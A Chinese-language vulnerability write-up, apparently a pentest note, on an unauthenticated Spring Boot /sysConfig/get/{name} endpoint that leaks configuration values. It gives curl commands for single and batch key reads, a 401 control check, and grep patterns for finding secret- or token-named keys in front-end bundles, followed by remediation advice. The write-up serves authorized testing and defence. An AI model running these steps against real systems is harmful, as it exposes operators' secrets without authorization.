# Spring Boot /sysConfig/get/{name} 零鉴权 KV 配置读取

## 原理

后端把系统配置做成 KV 表，暴露 `GET /sysConfig/get/{name}` 供前端拉运行期开关。该路径被放进了应用全局鉴权过滤器（Filter/Interceptor）的**白名单**，因此匿名请求直接落到 Controller，返回完整配置对象：

```json
{"del":false,"name":"gift_switch","desc":"转增功能开关","value":"1","type":"BOOLEAN","createdAt":"2023-06-07 17:45:46"}
```

`name` 段支持逗号分隔批量查询，返回值是以 key 为字段名的字典 —— 说明这是**按任意 key 通用取值**的接口，而不是写死的几个公开配置。

## 前置条件

- 目标为 Spring Boot / Java 自研后端，存在 `/sysConfig/` 前缀配置接口（常见于资金盘、商城、H5 业务的配置中心）。
- 无需任何账号、Cookie、Token；Cloudflare 等前置不影响 443 直连。
- 本机若有 mitmproxy / 企业代理，务必加 `--noproxy '*'`，否则可能拿到代理页导致假阴性。

## 复现步骤

### 1) 单点定性

```bash
curl -sk --noproxy '*' -D - "https://<TARGET>/sysConfig/get/gift_switch"
```

期望：

```
HTTP/2 200
content-type: application/json;charset=UTF-8
content-length: 125

{"del":false,"name":"gift_switch","desc":"转增功能开关","value":"1","type":"BOOLEAN","createdAt":"2023-06-07 17:45:46"}
```

### 2) 通用性验证（批量 key）

```bash
curl -sk --noproxy '*' "https://<TARGET>/sysConfig/get/fu_startTime,used_buy,gift_switch"
```

期望 200，形如：

```json
{
  "gift_switch": {"del":false,"name":"gift_switch","desc":"转增功能开关","value":"1","type":"BOOLEAN","createdAt":"..."},
  "used_buy":    {"del":false,"name":"used_buy","desc":"二手市场进入","value":"1","type":"BOOLEAN","createdAt":"..."},
  "fu_startTime":{"del":false,"name":"fu_startTime","desc":"福气开始时间","value":"2024-01-29","type":"DATE","createdAt":"..."}
}
```

一次请求拿到多个 key 的真实值，证明接口按 key 名通用取值。

### 3) 阴性对照（关键，防误判）

```bash
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' --noproxy '*' "https://<TARGET>/actuator/health"
```

实测回显：`401 845`，body 为统一错误页（`<img class="icon" src="../static/401.png"/>`）。

判读：
- 401 统一页 → 全局鉴权过滤确实存在，`/sysConfig/**` 被**白名单放行**，漏洞成立。
- 若对照也 200 → 只是整站没有鉴权，结论应改写为“站点整体无鉴权”，不是白名单绕过。

### 4) key 名收集（决定危害上限）

`/sysConfig/get/{name}` 本身不枚举 key，需要外部拿到 key 名。可行来源：

```bash
curl -sk --noproxy '*' "https://<TARGET>/" | grep -oE 'src="[^"]+\.js"'
# 对业务 bundle:
grep -oE "sysConfig[/A-Za-z0-9_,.-]*" app.js
grep -oE "[a-zA-Z_]+_(switch|key|ids|time|secret|address|token)" app.js
```

另外：业务接口回显、错误页、Swagger/actuator（若可达）、前端路由配置里的开关名，都能直接拿来当 `{name}`。

## 判据汇总 / 定级

| 条件 | 含义 |
|---|---|
| 匿名 GET 返回 `{name,desc,value,type,createdAt}` 对象 | 该 key 未鉴权可读 |
| 逗号分隔一次返回多 key | 通用 KV 读取，非固定公开配置 |
| 同主机 `/actuator/health` 等受保护路径 401 | 鉴权存在，属白名单误放行 |
| 读到的 value 仅业务开关/日期 | low（信息泄露面，未含密钥） |
| 读到通道 key / 地址白名单 / 第三方 secret | 按信息泄露实际危害上调 high+ |

## 常见失败 / 假阴性原因

1. **走本地代理**：返回代理页或 403，误判接口不存在。加 `--noproxy '*'`。
2. **只试一个 key 就下结论**：单 key 200 可能是硬编码的公开开关；必须用逗号批量 + 换成业务不常见的 key 复核。
3. **不做阴性对照**：全站匿名站点也会 200，会高估成“白名单绕过”。必须有 401 对照。
4. **key 名猜错**：接口对不存在的 key 通常返回空/`null`/404，不要据此判死；key 名必须从前端或业务接口里取。
5. **前缀差异**：部分实现是 `/sysConfig/get?name=`、`/sys/config/get/{name}` 或带 context-path（如 `/<app>/sysConfig/get/...`），路径 404 时先从前端 bundle 里确认真实前缀。
6. **不要顺手调写接口**：同族常有 `set/update/save`，会改生产开关，未经授权范围确认不要碰。

## 处置建议

- 把 `/sysConfig/**` 从鉴权白名单移除，或对含 secret/地址/密钥语义的 key 做服务端强制鉴权与脱敏；
- 配置值分级存储：公开开关与敏感密钥分表分接口，敏感项永远不返回明文；
- 审计该接口访问日志，排查是否存在对敏感 key 的批量拉取。